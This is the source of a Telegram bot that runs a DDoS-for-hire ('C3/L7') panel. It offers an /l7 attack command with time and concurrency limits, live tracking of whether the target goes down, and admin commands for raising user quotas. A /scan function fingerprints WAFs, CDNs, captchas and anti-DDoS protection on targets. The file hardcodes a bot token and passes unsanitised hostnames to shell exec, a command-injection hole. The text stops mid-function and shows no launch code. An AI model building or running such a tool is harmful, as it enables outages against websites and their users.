const { Telegraf, Markup } = require('telegraf');
const { spawn, exec } = require('child_process');
const os = require('os');
const fs = require('fs');
const https = require('https');
const http = require('http');
const path = require('path');
const dns = require('dns').promises;
const tls = require('tls');
const { URL } = require('url');

// ================= CONFIG =================
const BOT_TOKEN = '9287288317:AAFXWS2ESysadfs-jxKix_aN3E1sNpqa4Sc';
const GRUPO_ID = '@frenthaut';
const GRUPO_LINK = 'https://t.me/frenthaut';
const ADM_ID = 7963749932;

const LIMITE_FREE_TIME = 60;
const LIMITE_FREE_CORRENTES = 1;
const COOLDOWN_FREE = 60 * 1000;

const DB_USERS = './database_users.json';
const DB_BLOCK = './database_block.json';

const bot = new Telegraf(BOT_TOKEN);

// ================= PERSISTÊNCIA =================
function loadJSON(file, def) {
    try {
        if (!fs.existsSync(file)) { fs.writeFileSync(file, JSON.stringify(def, null, 2)); return def; }
        return JSON.parse(fs.readFileSync(file, 'utf8'));
    } catch { return def; }
}
function saveJSON(file, data) {
    try { fs.writeFileSync(file, JSON.stringify(data, null, 2)); } catch {}
}

let usersDB = loadJSON(DB_USERS, {});
let blockDB = loadJSON(DB_BLOCK, []);

// ================= CACHE GRUPO =================
const cacheGrupo = new Map();
const CACHE_TTL = 30 * 1000;

async function estaNoGrupo(idOrUser, force = false) {
    const key = String(idOrUser).toLowerCase();
    const now = Date.now();
    const c = cacheGrupo.get(key);
    if (!force && c && (now - c.ts) < CACHE_TTL) return c.ok;
    try {
        const m = await bot.telegram.getChatMember(GRUPO_ID, idOrUser);
        const ok = ['member', 'administrator', 'creator'].includes(m.status);
        cacheGrupo.set(key, { ok, ts: now });
        return ok;
    } catch {
        cacheGrupo.set(key, { ok: false, ts: now });
        return false;
    }
}
async function usuarioNoGrupo(ctx, force = false) {
    if (!ctx.from) return false;
    let ok = await estaNoGrupo(ctx.from.id, force);
    if (ok) return true;
    if (ctx.from.username) ok = await estaNoGrupo('@' + ctx.from.username, force);
    return ok;
}

function isAdm(id) { return Number(id) === ADM_ID; }

function getUser(id) {
    id = String(id);
    if (!usersDB[id]) usersDB[id] = { lang: null, time: LIMITE_FREE_TIME, correntes: LIMITE_FREE_CORRENTES, lastAttack: 0 };
    return usersDB[id];
}
function saveUser(id, data) { usersDB[String(id)] = data; saveJSON(DB_USERS, usersDB); }

// ================= i18n =================
const T = {
    pt: {
        askLang: '🌐 <b>Qual é sua linguagem?</b>\n\nEscolha abaixo:',
        langSet: (l) => `✅ Linguagem definida para <b>${l === 'pt' ? 'Português' : 'English'}</b>.`,
        restricted: (n) => `🔒 <b>ACESSO RESTRITO</b>\n━━━━━━━━━━━━━━━━━━━━\n\nOlá <b>${n}</b>!\n\nVocê precisa estar no grupo oficial para usar o bot.\n\n📖 <b>EX DE USO:</b>\n<code>/l7 alvo.com 60 1</code>\n<code>/scan alvo.com</code>\n\n👉 Entre no grupo e clique em <b>VERIFICAÇÃO</b>.`,
        joinGroup: '📢 ACESSAR O GRUPO',
        verify: '🔎 VERIFICAÇÃO',
        verified: '✅ Verificado! Você está no grupo.',
        notInGroup: '❌ Você ainda não está no grupo!',
        verifyErr: '❌ Erro ao verificar.',

        menuTitle: '🔥 <b>C3/L7 FREE</b>\n━━━━━━━━━━━━━━━━━━━━',
        accessGranted: '✅ <b>Acesso liberado</b>',
        yourLimits: '📊 <b>Seus limites:</b>',
        timeLabel: '⏱️ Time',
        corrLabel: '⚡ Correntes',
        commands: '📖 <b>COMANDOS:</b>',
        admCommands: '👑 <b>COMANDOS ADM:</b>',
        stDesc: 'status da VPS',
        scanDesc: 'análise de segurança do site',

        invalidTarget: '⚠️ Alvo inválido.',
        blocked: (s) => `⛔ <b>Alvo bloqueado</b>\n<code>${s}</code> não pode ser atacado.`,
        invalidTime: (min, max) => `⚠️ Time inválido. Use entre <b>${min}</b> e <b>${max}</b> segundos.`,
        invalidCorr: (max) => `⚠️ Correntes inválidas. Máximo: <b>${max}</b>.`,
        cooldown: (s) => `⏳ <b>Cooldown!</b> Aguarde <b>${s}s</b> para atacar novamente (conta free).`,
        busyCorr: (used, total) => `⚡ <b>Correntes em uso:</b> ${used}/${total}. Aguarde os ataques terminarem.`,
        starting: (a, c) => `🚀 Iniciando ataque contra <code>${a}</code> com <b>${c}</b> corrente(s)...`,
        usageL7: '⚠️ Uso: <code>/l7 alvo.com 60 1</code>',
        usageScan: '⚠️ Uso: <code>/scan alvo.com</code>',

        panelTitle: '🚀 <b>PAINEL DE ATAQUE</b>',
        targetLabel: '🎯 <b>Alvo:</b>',
        ipLabel: '📡 <b>IP:</b>',
        timeShort: '⏱️ <b>Tempo:</b>',
        elapsed: 'Decorrido:',
        remaining: 'Restam:',
        corrShort: '⚡ <b>Correntes:</b>',
        progress: '📊 <b>Progresso:</b>',
        targetStatus: '📡 <b>Status do alvo:</b>',
        lastCheck: '📋 <b>Última verificação:</b>',
        stopBtn: '⏹️ STOP',

        statusOnline: 'ONLINE',
        statusUnstable: 'INSTÁVEL',
        statusOff: 'ALVO OFF',
        statusErr: 'ERRO',

        endedTitle: '⏹️ <b>ATAQUE FINALIZADO</b>',
        duration: '⏱️ <b>Duração:</b>',
        summary: '📊 <b>Resumo:</b>',
        onlineLabel: '🟢 Online:',
        unstableLabel: '🟡 Instável:',
        offLabel: '🔴 Caiu:',
        stoppedTitle: '⏹️ <b>Ataque interrompido</b>',
        corrReleased: '⚡ Correntes liberadas:',
        alreadyFinished: '⚠️ Ataque já finalizado.',
        notYours: '❌ Este ataque não é seu.',

        admUsageTempo: '⚠️ Uso: /tempo id time correntes',
        admInvalidTime: '⚠️ Time inválido (1-3600).',
        admInvalidCorr: '⚠️ Correntes inválidas (1-50).',
        admUserUpdated: '✅ <b>Usuário atualizado</b>',
        admIdLabel: '🆔 ID:',
        admUsageBlok: '⚠️ Uso: /blok site.com',
        admBlocked: (s) => `⛔ <b>Site bloqueado:</b> <code>${s}</code>`,

        vpsTitle: '🖥️ <b>STATUS DA VPS</b>',
        ram: '🧠 <b>RAM</b>',
        used: 'Usada:',
        cpu: '⚙️ <b>CPU</b>',
        cores: 'núcleos',
        load: 'Carga:',
        disk: '💾 <b>Disco</b>',
        diskUsed: 'Usado:',
        errGeneric: (e) => `❌ ${e}`,

        // scan
        scanStarting: (u) => `🔎 <b>Iniciando varredura de segurança...</b>\n🌐 <code>${u}</code>\n\n⏳ Aguarde...`,
        scanErr: (e) => `❌ <b>Erro na varredura:</b>\n<code>${e}</code>`,
        scanTarget: 'Alvo',
        scanStatus: 'Status Code',
        scanServer: 'Server',
    },
    en: {
        askLang: '🌐 <b>What is your language?</b>\n\nChoose below:',
        langSet: (l) => `✅ Language set to <b>${l === 'pt' ? 'Português' : 'English'}</b>.`,
        restricted: (n) => `🔒 <b>RESTRICTED ACCESS</b>\n━━━━━━━━━━━━━━━━━━━━\n\nHello <b>${n}</b>!\n\nYou must be in the official group to use this bot.\n\n📖 <b>USAGE EXAMPLE:</b>\n<code>/l7 target.com 60 1</code>\n<code>/scan target.com</code>\n\n👉 Join the group and click <b>VERIFY</b>.`,
        joinGroup: '📢 JOIN GROUP',
        verify: '🔎 VERIFY',
        verified: '✅ Verified! You are in the group.',
        notInGroup: '❌ You are not in the group yet!',
        verifyErr: '❌ Verification error.',

        menuTitle: '🔥 <b>C3/L7 FREE</b>\n━━━━━━━━━━━━━━━━━━━━',
        accessGranted: '✅ <b>Access granted</b>',
        yourLimits: '📊 <b>Your limits:</b>',
        timeLabel: '⏱️ Time',
        corrLabel: '⚡ Concurrent',
        commands: '📖 <b>COMMANDS:</b>',
        admCommands: '👑 <b>ADMIN COMMANDS:</b>',
        stDesc: 'VPS status',
        scanDesc: 'website security analysis',

        invalidTarget: '⚠️ Invalid target.',
        blocked: (s) => `⛔ <b>Target blocked</b>\n<code>${s}</code> cannot be attacked.`,
        invalidTime: (min, max) => `⚠️ Invalid time. Use between <b>${min}</b> and <b>${max}</b> seconds.`,
        invalidCorr: (max) => `⚠️ Invalid concurrent. Max: <b>${max}</b>.`,
        cooldown: (s) => `⏳ <b>Cooldown!</b> Wait <b>${s}s</b> before attacking again (free account).`,
        busyCorr: (used, total) => `⚡ <b>Concurrent in use:</b> ${used}/${total}. Wait for attacks to finish.`,
        starting: (a, c) => `🚀 Starting attack against <code>${a}</code> with <b>${c}</b> concurrent...`,
        usageL7: '⚠️ Usage: <code>/l7 target.com 60 1</code>',
        usageScan: '⚠️ Usage: <code>/scan target.com</code>',

        panelTitle: '🚀 <b>ATTACK PANEL</b>',
        targetLabel: '🎯 <b>Target:</b>',
        ipLabel: '📡 <b>IP:</b>',
        timeShort: '⏱️ <b>Time:</b>',
        elapsed: 'Elapsed:',
        remaining: 'Remaining:',
        corrShort: '⚡ <b>Concurrent:</b>',
        progress: '📊 <b>Progress:</b>',
        targetStatus: '📡 <b>Target status:</b>',
        lastCheck: '📋 <b>Last check:</b>',
        stopBtn: '⏹️ STOP',

        statusOnline: 'ONLINE',
        statusUnstable: 'UNSTABLE',
        statusOff: 'TARGET OFF',
        statusErr: 'ERROR',

        endedTitle: '⏹️ <b>ATTACK FINISHED</b>',
        duration: '⏱️ <b>Duration:</b>',
        summary: '📊 <b>Summary:</b>',
        onlineLabel: '🟢 Online:',
        unstableLabel: '🟡 Unstable:',
        offLabel: '🔴 Down:',
        stoppedTitle: '⏹️ <b>Attack stopped</b>',
        corrReleased: '⚡ Concurrent released:',
        alreadyFinished: '⚠️ Attack already finished.',
        notYours: '❌ This attack is not yours.',

        admUsageTempo: '⚠️ Usage: /tempo id time concurrent',
        admInvalidTime: '⚠️ Invalid time (1-3600).',
        admInvalidCorr: '⚠️ Invalid concurrent (1-50).',
        admUserUpdated: '✅ <b>User updated</b>',
        admIdLabel: '🆔 ID:',
        admUsageBlok: '⚠️ Usage: /blok site.com',
        admBlocked: (s) => `⛔ <b>Site blocked:</b> <code>${s}</code>`,

        vpsTitle: '🖥️ <b>VPS STATUS</b>',
        ram: '🧠 <b>RAM</b>',
        used: 'Used:',
        cpu: '⚙️ <b>CPU</b>',
        cores: 'cores',
        load: 'Load:',
        disk: '💾 <b>Disk</b>',
        diskUsed: 'Used:',
        errGeneric: (e) => `❌ ${e}`,

        scanStarting: (u) => `🔎 <b>Starting security scan...</b>\n🌐 <code>${u}</code>\n\n⏳ Please wait...`,
        scanErr: (e) => `❌ <b>Scan error:</b>\n<code>${e}</code>`,
        scanTarget: 'Target',
        scanStatus: 'Status Code',
        scanServer: 'Server',
    }
};

function tr(id) {
    const u = getUser(id);
    return T[u.lang || 'pt'] || T.pt;
}

// ================= UTILS =================
function formatBytes(b) {
    if (b === 0) return '0 B';
    const k = 1024, s = ['B', 'KB', 'MB', 'GB', 'TB'];
    const i = Math.floor(Math.log(b) / Math.log(k));
    return parseFloat((b / Math.pow(k, i)).toFixed(2)) + ' ' + s[i];
}
function gerarBarra(p, t = 12) {
    p = Math.max(0, Math.min(100, Number(p) || 0));
    const f = Math.round((p / 100) * t);
    return '▰'.repeat(f) + '▱'.repeat(t - f);
}

// ================= RESOLUÇÃO IP =================
async function resolverIPExtremo(host) {
    let hostname = host.replace(/^https?:\/\//, '').split('/')[0].split(':')[0].trim();
    if (!hostname) return 'N/A';
    try { const r = await dns.resolve4(hostname); if (r && r.length) return r[0]; } catch {}
    try { const r = await dns.resolve6(hostname); if (r && r.length) return r[0]; } catch {}
    try { const r = await dns.lookup(hostname, { family: 0 }); if (r && r.address) return r.address; } catch {}
    try {
        const out = await new Promise((resolve) => {
            exec(`dig +short ${hostname} A | head -1`, (e, so) => resolve(e ? '' : so.trim()));
        });
        if (out) return out;
    } catch {}
    try {
        const out = await new Promise((resolve) => {
            exec(`getent hosts ${hostname} | head -1 | awk '{print $1}'`, (e, so) => resolve(e ? '' : so.trim()));
        });
        if (out) return out;
    } catch {}
    return 'N/A';
}

// ================= CHECK ALVO =================
function checarAlvo(target) {
    return new Promise((resolve) => {
        const url = target.startsWith('http') ? target : `https://${target}`;
        const lib = url.startsWith('https') ? https : http;
        const start = Date.now();
        let done = false;
        const finish = (obj) => { if (!done) { done = true; resolve({ ...obj, ping: Date.now() - start }); } };

        const req = lib.get(url, { timeout: 6000, headers: { 'User-Agent': 'Mozilla/5.0' } }, (res) => {
            const code = res.statusCode;
            if (code >= 200 && code < 400) finish({ tipo: 'online', motivo: `HTTP ${code}`, ok: true, caiu: false });
            else finish({ tipo: 'unstable', motivo: `HTTP ${code}`, ok: false, caiu: false });
            req.destroy();
        });

        req.on('error', (err) => {
            const c = err.code;
            if (c === 'ETIMEDOUT' || c === 'ESOCKETTIMEDOUT') finish({ tipo: 'off', motivo: 'Timeout', ok: false, caiu: true });
            else if (c === 'ECONNREFUSED') finish({ tipo: 'unstable', motivo: 'ECONNREFUSED', ok: false, caiu: false });
            else if (c === 'ENOTFOUND') finish({ tipo: 'off', motivo: 'DNS', ok: false, caiu: true });
            else if (c === 'ECONNRESET') finish({ tipo: 'unstable', motivo: 'ECONNRESET', ok: false, caiu: false });
            else finish({ tipo: 'unstable', motivo: c || '?', ok: false, caiu: false });
        });

        req.on('timeout', () => {
            req.destroy();
            finish({ tipo: 'off', motivo: 'Timeout', ok: false, caiu: true });
        });
    });
}

// ================= GERENCIADOR ATAQUES =================
const attacks = new Map();
const userAttacks = new Map();
let attackSeq = 0;
function novoAttackId() { return `ATK-${Date.now()}-${++attackSeq}`; }

function correntesEmUso(userId) {
    const set = userAttacks.get(String(userId));
    if (!set) return 0;
    let total = 0;
    for (const id of set) {
        const a = attacks.get(id);
        if (a && !a.parado) total += a.correntesUsadas;
    }
    return total;
}

function stopAttack(attackId) {
    const a = attacks.get(attackId);
    if (!a || a.parado) return false;
    a.parado = true;
    if (a.timer) { clearInterval(a.timer); a.timer = null; }
    for (const p of a.processes) {
        try { process.kill(-p.pid, 'SIGKILL'); } catch { try { p.kill('SIGKILL'); } catch {} }
    }
    a.processes = [];
    const set = userAttacks.get(String(a.userId));
    if (set) set.delete(attackId);
    attacks.delete(attackId);
    return true;
}

function statusTexto(t, tipo) {
    let label, emoji;
    if (tipo === 'online') { label = t.statusOnline; emoji = '🟢'; }
    else if (tipo === 'off') { label = t.statusOff; emoji = '🔴'; }
    else if (tipo === 'unstable') { label = t.statusUnstable; emoji = '🟡'; }
    else { label = t.statusErr; emoji = '🔴'; }
    return { emoji, label };
}

async function painelAtaque(ctx, attackId) {
    const a = attacks.get(attackId);
    if (!a || a.parado) return;
    const t = tr(a.userId);

    const decorrido = Math.floor((Date.now() - a.inicio) / 1000);
    const restante = Math.max(0, a.tempo - decorrido);
    const pct = Math.min(100, Math.floor((decorrido / a.tempo) * 100));
    const barra = gerarBarra(pct, 14);

    let status;
    try { status = await checarAlvo(a.alvo); } catch (e) { status = { tipo: 'err', motivo: e.message, ok: false, caiu: false, ping: 0 }; }

    const st = statusTexto(t, status.tipo);
    const hora = new Date().toLocaleTimeString('pt-BR', { hour12: false });

    a.ultimaVerif = `${st.emoji} <code>${hora}</code> — ${status.motivo}${status.ping ? ` (${status.ping}ms)` : ''}`;
    if (!a.historico) a.historico = [];
    a.historico.push(a.ultimaVerif);
    if (a.historico.length > 50) a.historico.shift();

    const texto =
        `╔══════════════════════╗\n` +
        `   ${t.panelTitle}\n` +
        `╚══════════════════════╝\n\n` +
        `${t.targetLabel} <code>${a.alvo}</code>\n` +
        `${t.ipLabel} <code>${a.ip}</code>\n` +
        `${t.timeShort} ${a.tempo}s  ·  ${t.elapsed} ${decorrido}s  ·  ${t.remaining} ${restante}s\n` +
        `${t.corrShort} ${a.correntesUsadas}\n\n` +
        `${t.progress}\n` +
        `<code>${barra} ${pct}%</code>\n\n` +
        `${t.targetStatus}\n` +
        `${st.emoji} <b>${st.label}</b> · <i>${status.motivo}</i>\n\n` +
        `${t.lastCheck}\n` +
        `  ${a.ultimaVerif}\n` +
        `━━━━━━━━━━━━━━━━━━━━`;

    const kb = Markup.inlineKeyboard([[Markup.button.callback(t.stopBtn, `stop_${attackId}`)]]);

    try {
        await ctx.telegram.editMessageText(a.chatId, a.msgId, null, texto, {
            parse_mode: 'HTML', disable_web_page_preview: true, ...kb
        });
    } catch {}

    if (restante <= 0) {
        clearInterval(a.timer); a.timer = null;
        const online = a.historico.filter(x => x.includes('🟢')).length;
        const caiu = a.historico.filter(x => x.includes('🔴')).length;
        const instavel = a.historico.filter(x => x.includes('🟡')).length;

        const resumo =
            `╔══════════════════════╗\n` +
            `   ${t.endedTitle}\n` +
            `╚══════════════════════╝\n\n` +
            `${t.targetLabel} <code>${a.alvo}</code>\n` +
            `${t.ipLabel} <code>${a.ip}</code>\n` +
            `${t.duration} ${a.tempo}s\n${t.corrShort} ${a.correntesUsadas}\n\n` +
            `${t.summary}\n${t.onlineLabel} <b>${online}</b>\n${t.unstableLabel} <b>${instavel}</b>\n${t.offLabel} <b>${caiu}</b>\n` +
            `━━━━━━━━━━━━━━━━━━━━`;

        try { await ctx.telegram.editMessageText(a.chatId, a.msgId, null, resumo, { parse_mode: 'HTML' }); } catch {}
        stopAttack(attackId);
    }
}

// ================= SISTEMA DE SCAN =================
const SCAN_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'Accept-Language': 'pt-BR,pt;q=0.9,en;q=0.8',
};

const SCAN_SIGNATURES = {
    'Cloudflare CDN': [
        { type: 'header', key: 'cf-ray' },
        { type: 'header', key: 'cf-cache-status' },
        { type: 'header', key: 'server', value: 'cloudflare' },
    ],
    'Cloudflare UAM / JS Challenge': [
        { type: 'body', key: 'cf-browser-verification' },
        { type: 'body', key: 'checking your browser before accessing' },
        { type: 'body', key: 'cf-challenge-running' },
        { type: 'body', key: 'cf-challenge' },
    ],
    'Cloudflare Turnstile': [
        { type: 'body', key: 'challenges.cloudflare.com/turnstile' },
        { type: 'body', key: 'cf-turnstile' },
        { type: 'body', key: 'turnstile' },
        { type: 'body', key: 'cf-turnstile-response' },
        { type: 'body', key: 'data-sitekey' },
    ],
    'Akamai WAF / CDN': [
        { type: 'header', key: 'x-akamai-transformed' },
        { type: 'header', key: 'x-akamai-request-id' },
        { type: 'header', key: 'server', value: 'akamaighost' },
    ],
    'Sucuri WAF': [
        { type: 'header', key: 'x-sucuri-id' },
        { type: 'header', key: 'x-sucuri-cache' },
        { type: 'header', key: 'server', value: 'sucuri' },
    ],
    'Imperva / Incapsula': [
        { type: 'header', key: 'x-iinfo' },
        { type: 'header', key: 'x-cdn', value: 'incapsula' },
        { type: 'header', key: 'set-cookie', value: 'incap_ses' },
        { type: 'header', key: 'set-cookie', value: 'visid_incap' },
    ],
    'AWS CloudFront / AWS WAF': [
        { type: 'header', key: 'x-amz-cf-id' },
        { type: 'header', key: 'x-amz-cf-pop' },
        { type: 'header', key: 'via', value: 'cloudfront' },
        { type: 'header', key: 'server', value: 'cloudfront' },
    ],
    'Azure Front Door / Azure WAF': [
        { type: 'header', key: 'x-azure-ref' },
        { type: 'header', key: 'x-fd-healthprobe' },
        { type: 'header', key: 'x-msedge-ref' },
    ],
    'Fastly CDN': [
        { type: 'header', key: 'x-served-by', value: 'cache-' },
        { type: 'header', key: 'x-fastly-request-id' },
        { type: 'header', key: 'via', value: 'varnish' },
    ],
    'Google Front End (GSE / Blogger)': [
        { type: 'header', key: 'server', value: 'gse' },
        { type: 'header', key: 'server', value: 'gws' },
    ],
    'Google reCAPTCHA': [
        { type: 'body', key: 'www.google.com/recaptcha' },
        { type: 'body', key: 'recaptcha/api' },
        { type: 'body', key: 'g-recaptcha' },
    ],
    'hCaptcha': [
        { type: 'body', key: 'hcaptcha.com' },
        { type: 'body', key: 'h-captcha' },
    ],
    'Captcha (Generic)': [
        { type: 'body', key: 'captcha' },
    ],
    'Rate Limiting': [
        { type: 'status', value: 429 },
        { type: 'header', key: 'retry-after' },
    ],
    'Bot Protection': [
        { type: 'body', key: 'datadome' },
        { type: 'body', key: 'perimeterx' },
        { type: 'body', key: 'kasada' },
        { type: 'body', key: 'bot detection' },
    ],
    'DDoS Protection': [
        { type: 'body', key: 'ddos protection' },
        { type: 'body', key: 'under attack mode' },
    ],
    'Generic WAF': [
        { type: 'header', key: 'x-waf' },
        { type: 'body', key: 'web application firewall' },
    ],
};

const SECURITY_HEADERS_MAP = {
    'Content-Security-Policy (CSP)': 'content-security-policy',
    'X-Frame-Options': 'x-frame-options',
    'X-XSS-Protection': 'x-xss-protection',
    'Strict-Transport-Security (HSTS)': 'strict-transport-security',
    'Referrer-Policy': 'referrer-policy',
    'Permissions-Policy': 'permissions-policy',
    'Cross-Origin-Opener-Policy (COOP)': 'cross-origin-opener-policy',
    'Cross-Origin-Embedder-Policy (COEP)': 'cross-origin-embedder-policy',
    'Cross-Origin-Resource-Policy (CORP)': 'cross-origin-resource-policy',
};

// fetch manual (suporta redirects, timeout, body limit)
function fetchScan(url, timeout = 12000, maxRedirects = 5) {
    return new Promise((resolve, reject) => {
        let redirects = 0;
        const go = (u) => {
            let parsed;
            try { parsed = new URL(u); } catch (e) { return reject(e); }
            const lib = parsed.protocol === 'https:' ? https : http;
            const req = lib.get(u, { timeout, headers: SCAN_HEADERS, rejectUnauthorized: false }, (res) => {
                if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location && redirects < maxRedirects) {
                    redirects++;
                    res.resume();
                    try { return go(new URL(res.headers.location, u).toString()); } catch (e) { return reject(e); }
                }
                let body = '';
                res.setEncoding('utf8');
                res.on('data', (c) => { if (body.length < 30000) body += c; });
                res.on('end', () => {
                    resolve({
                        status: res.statusCode,
                        headers: res.headers,
                        body: body,
                        finalUrl: u,
                    });
                });
            });
            req.on('error', reject);
            req.on('timeout', () => { req.destroy(); reject(new Error('Timeout')); });
        };
        go(url);
    });
}

function checkSig(sig, resp) {
    const h = {};
    for (const k in resp.headers) h[k.toLowerCase()] = String(resp.headers[k]).toLowerCase();
    const body = (resp.body || '').slice(0, 15000).toLowerCase();

    if (sig.type === 'header') {
        const key = sig.key.toLowerCase();
        if (key in h) {
            if (!sig.value) return true;
            return h[key].includes(sig.value.toLowerCase());
        }
        return false;
    }
    if (sig.type === 'body') return body.includes(sig.key.toLowerCase());
    if (sig.type === 'status') return resp.status === sig.value;
    return false;
}

async function checkPublicFile(base, file) {
    try {
        const r = await fetchScan(base.replace(/\/+$/, '') + '/' + file, 8000, 2);
        return r.status === 200 && (r.body || '').length > 10;
    } catch { return false; }
}

function checkTLS(hostname) {
    return new Promise((resolve) => {
        try {
            const sock = tls.connect({ host: hostname, port: 443, servername: hostname, timeout: 8000, rejectUnauthorized: false }, () => {
                const cert = sock.getPeerCertificate();
                const version = sock.getProtocol();
                let daysLeft = null;
                if (cert && cert.valid_to) {
                    daysLeft = Math.floor((new Date(cert.valid_to) - Date.now()) / 86400000);
                }
                const issuer = (cert && cert.issuer && cert.issuer.O) || 'unknown';
                sock.end();
                resolve({ ok: true, version, daysLeft, issuer });
            });
            sock.on('error', (e) => resolve({ ok: false, error: e.message }));
            sock.on('timeout', () => { sock.destroy(); resolve({ ok: false, error: 'Timeout' }); });
        } catch (e) { resolve({ ok: false, error: e.message }); }
    });
}

// SCAN PRINCIPAL
async function scanSite(target) {
    let url = target.trim();
    if (!url.startsWith('http://') && !url.startsWith('https://')) url = 'https://' + url;
    const parsed = new URL(url);
    const base = `${parsed.protocol}//${parsed.host}`;

    const resp = await fetchScan(url, 12000);

    const linhas = [];
    linhas.push(`🔎 <b>WEBSITE SECURITY SCAN</b>`);
    linhas.push(`> 🌐 <b>Target:</b> <code>${url}</code>`);
    linhas.push(`> 📊 <b>Status Code:</b> ${resp.status}`);
    linhas.push(`> 🖥️ <b>Server:</b> ${resp.headers['server'] || 'Hidden'}`);
    linhas.push('');

    // WAF / CDN
    const results = Object.entries(SCAN_SIGNATURES).map(([name, sigs]) => ({
        name,
        found: sigs.some(sig => checkSig(sig, resp))
    }));
    results.sort((a, b) => (b.found ? 1 : 0) - (a.found ? 1 : 0));

    linhas.push('🛡️ <b>WAF / CDN / Protection</b>');
    for (const r of results) {
        linhas.push(`${r.found ? '✅' : '❌'} ${r.name}`);
    }
    linhas.push('');

    // Security headers
    const h = {};
    for (const k in resp.headers) h[k.toLowerCase()] = resp.headers[k];
    linhas.push('🔒 <b>Security Headers</b>');
    for (const [label, key] of Object.entries(SECURITY_HEADERS_MAP)) {
        const found = key in h;
        linhas.push(`${found ? '✅' : '❌'} ${label}`);
        if (found && key === 'content-security-policy') {
            const csp = String(h[key]).toLowerCase();
            if (csp.includes('unsafe-inline') || csp.includes('unsafe-eval')) {
                linhas.push('   ⚠️ CSP contains unsafe-inline/eval');
            }
        }
    }
    linhas.push('');

    // Public files
    linhas.push('📁 <b>Public Files</b>');
    const pubFiles = ['robots.txt', 'sitemap.xml', 'security.txt', '.well-known/security.txt'];
    const pubRes = await Promise.all(pubFiles.map(f => checkPublicFile(base, f)));
    pubFiles.forEach((f, i) => linhas.push(`${pubRes[i] ? '✅' : '❌'} ${f}`));
    linhas.push('');

    // TLS
    linhas.push('🔐 <b>Transport Security</b>');
    const tlsRes = await checkTLS(parsed.hostname);
    if (tlsRes.ok) {
        linhas.push(`✅ Uses HTTPS`);
        linhas.push(`✅ Modern TLS protocol — ${tlsRes.version}`);
        if (tlsRes.daysLeft !== null) {
            linhas.push(`✅ Certificate validity — ${tlsRes.daysLeft} days left`);
        }
        linhas.push(`   Issuer: ${tlsRes.issuer}`);
    } else {
        linhas.push(`❌ TLS check failed: ${tlsRes.error}`);
    }
    linhas.push('');

    // Check-host (multi-node)
    try {
        linhas.push('🌍 <b>Multi-node HTTP Check</b>');
        const start = await new Promise((resolve, reject) => {
            const req = https.get('https://check-host.net/check-http?host=' + encodeURIComponent(url), {
                headers: { 'Accept': 'application/json' }, timeout: 15000
            }, (res) => {
                let b = '';
                res.on('data', c => b += c);
                res.on('end', () => { try { resolve(JSON.parse(b)); } catch { reject(new Error('parse')); } });
            });
            req.on('error', reject);
            req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
        });

        const requestId = start.request_id;
        if (requestId) {
            await new Promise(r => setTimeout(r, 7000));
            const result = await new Promise((resolve, reject) => {
                const req = https.get('https://check-host.net/check-result/' + requestId, {
                    headers: { 'Accept': 'application/json' }, timeout: 15000
                }, (res) => {
                    let b = '';
                    res.on('data', c => b += c);
                    res.on('end', () => { try { resolve(JSON.parse(b)); } catch { reject(new Error('parse')); } });
                });
                req.on('error', reject);
                req.on('timeout', () => { req.destroy(); reject(new Error('timeout')); });
            });

            if (result && Object.keys(result).length) {
                for (const [node, data] of Object.entries(result)) {
                    if (!data) { linhas.push(`  ${node} → timeout`); continue; }
                    try {
                        const e = data[0];
                        const status = e[0];
                        const ms = typeof e[1] === 'number' ? Math.round(e[1] * 1000) : '?';
                        const code = e.length > 3 ? e[3] : '?';
                        linhas.push(`  ${node} → ${code} - ${ms}ms - ${status}`);
                    } catch {
                        linhas.push(`  ${node} → ${JSON.stringify(data)}`);
                    }
                }
                linhas.push('');
                linhas.push(`🔗 <b>Full report:</b> https://check-host.net/check-report/${requestId}`);
            } else {
                linhas.push('  ❌ sem resultado dos nodes');
            }
        } else {
            linhas.push('  ❌ não conseguiu iniciar o check');
        }
    } catch (e) {
        linhas.push(`  ❌ check-host error: ${e.message}`);
    }

    return linhas.join('\n');
}

// ================= MIDDLEWARE =================
const ISENTOS = ['start', 'menu', 'verificar'];

bot.use(async (ctx, next) => {
    if (!ctx.chat || ctx.chat.type !== 'private') return next();
    const txt = ctx.message && ctx.message.text;
    if (!txt || !txt.startsWith('/')) return next();
    const cmd = txt.slice(1).split(/\s+/)[0].split('@')[0].toLowerCase();
    if (ISENTOS.includes(cmd)) return next();

    const ok = await usuarioNoGrupo(ctx, false);
    if (!ok) {
        const t = tr(ctx.from.id);
        return ctx.replyWithHTML(t.restricted(ctx.from.first_name || 'user'), Markup.inlineKeyboard([
            [Markup.button.url(t.joinGroup, GRUPO_LINK)],
            [Markup.button.callback(t.verify, 'verificar')]
        ]));
    }
    return next();
});

// ================= START =================
bot.start(async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    const u = getUser(ctx.from.id);

    if (!u.lang) {
        return ctx.replyWithHTML(T.pt.askLang, Markup.inlineKeyboard([
            [Markup.button.callback('🇧🇷 Português', 'lang_pt')],
            [Markup.button.callback('🇺🇸 English', 'lang_en')]
        ]));
    }

    const t = tr(ctx.from.id);
    const ok = await usuarioNoGrupo(ctx, true);
    if (!ok) {
        return ctx.replyWithHTML(t.restricted(ctx.from.first_name || 'user'), Markup.inlineKeyboard([
            [Markup.button.url(t.joinGroup, GRUPO_LINK)],
            [Markup.button.callback(t.verify, 'verificar')]
        ]));
    }
    return ctx.replyWithHTML(menuTexto(ctx.from.id));
});

bot.action(/^lang_(pt|en)$/, async (ctx) => {
    const lang = ctx.match[1];
    const u = getUser(ctx.from.id);
    u.lang = lang; saveUser(ctx.from.id, u);
    const t = tr(ctx.from.id);
    await ctx.answerCbQuery(t.langSet(lang));
    try { await ctx.editMessageText(t.langSet(lang), { parse_mode: 'HTML' }); } catch {}

    const ok = await usuarioNoGrupo(ctx, true);
    if (!ok) {
        return ctx.replyWithHTML(t.restricted(ctx.from.first_name || 'user'), Markup.inlineKeyboard([
            [Markup.button.url(t.joinGroup, GRUPO_LINK)],
            [Markup.button.callback(t.verify, 'verificar')]
        ]));
    }
    return ctx.replyWithHTML(menuTexto(ctx.from.id));
});

function menuTexto(userId) {
    const t = tr(userId);
    const u = getUser(userId);
    const adm = isAdm(userId);
    let s = `${t.menuTitle}\n\n${t.accessGranted}\n\n`;
